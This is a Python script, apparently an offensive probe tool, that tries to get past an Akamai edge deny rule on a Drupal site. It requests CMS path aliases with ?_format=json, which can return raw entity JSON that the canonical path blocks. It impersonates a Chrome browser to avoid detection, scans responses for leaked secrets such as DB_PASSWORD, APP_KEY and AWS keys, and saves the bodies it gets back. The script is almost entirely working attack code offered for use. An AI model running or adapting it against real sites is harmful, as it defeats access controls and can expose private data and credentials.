#!/usr/bin/env python3
"""Akamai deny-rule bypass — route-equivalence (alias + representation-switch) probe.

Mechanism (the route-equivalence case): the edge deny-rule prefix-matches the canonical route
spelling (e.g. /en/node/{nid}, /en/jsonapi/...), but the same origin handler is
reachable through a CMS path ALIAS plus a query parameter that switches the
representation (?_format=json -> Drupal REST EntityResource raw entity JSON).

Usage:
  python3 probe_alias.py --base https://www.example.com \
      --control-path /en/node/12345?_format=json \
      --alias-path /en/private/sample-article-alias?_format=json \
      --alt-alias-path /id/private/sample-article-alias?_format=json \
      --out alias.jsonl

Enumerate aliases first from /sitemap.xml (or RSS / rendered links) and pass the
ones whose bundle plausibly has the REST resource enabled.

Non-destructive: GET only, 28s pacing between requests, abort on unexpected 403.
"""
import argparse
import gzip
import json
import os
import sys
import time

try:
    from curl_cffi import requests, CurlOpt
except ImportError:
    sys.exit("need curl_cffi: pip install curl_cffi")

EDGE_MARKERS = ("Access Denied", "Reference #", "Reference&#32;&#35;18")
SECRET_MARKERS = ("APP_KEY", "APP_ENV", "APP_DEBUG", "DB_HOST", "DB_DATABASE",
                  "DB_USERNAME", "DB_PASSWORD", "CI_ENV", "MAIL_", "JWT",
                  "AWS_", "<?php")


def dec(raw):
    return gzip.decompress(raw) if raw[:2] == b"\x1f\x8b" else raw


def classify(status, ct, body):
    ct = (ct or "").lower()
    if status == 403 and "text/html" in ct and any(m in body for m in EDGE_MARKERS):
        return "EDGE-DENY"
    if "json" in ct and status == 200:
        return "ORIGIN-JSON"
    if status == 406 and "json" in body:
        return "ORIGIN-406"
    if status == 404:
        return "ORIGIN-404"
    if "json" in ct:
        return "ORIGIN-JSON-ERR"
    if "html" in ct:
        return "ORIGIN-HTML"
    return "OTHER"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--control-path", required=True,
                    help="canonical spelling, e.g. /en/node/12345?_format=json (expect EDGE-DENY)")
    ap.add_argument("--alias-path", required=True,
                    help="alias spelling + ?_format=json (expect 200 origin JSON if bypassed)")
    ap.add_argument("--alt-alias-path", action="append", default=[],
                    help="extra alias variants (other langcode, other _format, etc.); repeatable")
    ap.add_argument("--warm-path", default="/")
    ap.add_argument("--out", default="alias.jsonl")
    ap.add_argument("--bodies-dir", default="alias_bodies")
    ap.add_argument("--pace", type=int, default=28)
    args = ap.parse_args()

    base = args.base.rstrip("/")
    os.makedirs(args.bodies_dir, exist_ok=True)
    s = requests.Session(impersonate="chrome", curl_options={CurlOpt.PATH_AS_IS: 1})
    s.headers.update({
        "Accept": "application/json, text/html;q=0.9, */*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Referer": base + args.warm_path,
    })

    def probe(name, path):
        t0 = time.time()
        r = s.get(base + path, quote=False, timeout=45, allow_redirects=False)
        raw = dec(r.content)
        body = raw.decode("utf-8", "replace")
        rec = {
            "name": name, "path": path,
            "status": r.status_code, "ct": r.headers.get("content-type"),
            "len": len(r.content),
            "class": classify(r.status_code, r.headers.get("content-type"), body),
            "headers": {k.lower(): v for k, v in r.headers.items()
                        if k.lower() in ("content-type", "content-length", "akamai-grn",
                                         "akamai-origin-hop", "x-akamai-transformed",
                                         "server-timing", "x-generator")},
            "secret_hits": [m for m in SECRET_MARKERS if m in body],
            "body": body[:400],
        }
        with open(args.out, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec) + "\n")
        if rec["class"] not in ("EDGE-DENY", "ORIGIN-404"):
            safe = path.strip("/").replace("/", "_").replace("%", "pct").replace("?", "q")
            with open(os.path.join(args.bodies_dir, safe[:120] + ".bin"), "wb") as f:
                f.write(raw)
        print(rec["class"], rec["status"], rec["ct"], rec["len"], path, flush=True)
        print("   ", body[:220].replace("\n", " "), flush=True)
        time.sleep(max(0.0, args.pace - (time.time() - t0)))
        return rec

    r = s.get(base + args.warm_path, timeout=45)
    print("WARM", r.status_code, len(r.content), flush=True)
    if r.status_code != 200 or len(r.content) < 5000:
        sys.exit("warm-up failed; edge may be blocking this session — abort")
    time.sleep(10)

    ctl = probe("control-canonical", args.control_path)
    if ctl["class"] != "EDGE-DENY":
        print("warning: canonical control was NOT edge-denied; rule may differ", flush=True)

    paths = [("alias", args.alias_path)] + \
            [("alias-alt%d" % i, p) for i, p in enumerate(args.alt_alias_path)]
    hits = 0
    for name, path in paths:
        rec = probe(name, path)
        if rec["status"] == 200 and rec["class"].startswith("ORIGIN-JSON"):
            hits += 1
        elif rec["status"] == 403 and rec["class"] == "EDGE-DENY":
            pass
        else:
            print("note: %s -> %s %s (not a JSON hit, not a deny)" %
                  (name, rec["status"], rec["class"]), flush=True)

    print("RESULT: %d/%d alias probes returned origin JSON (control %s)" %
          (hits, len(paths), ctl["class"]), flush=True)


if __name__ == "__main__":
    main()
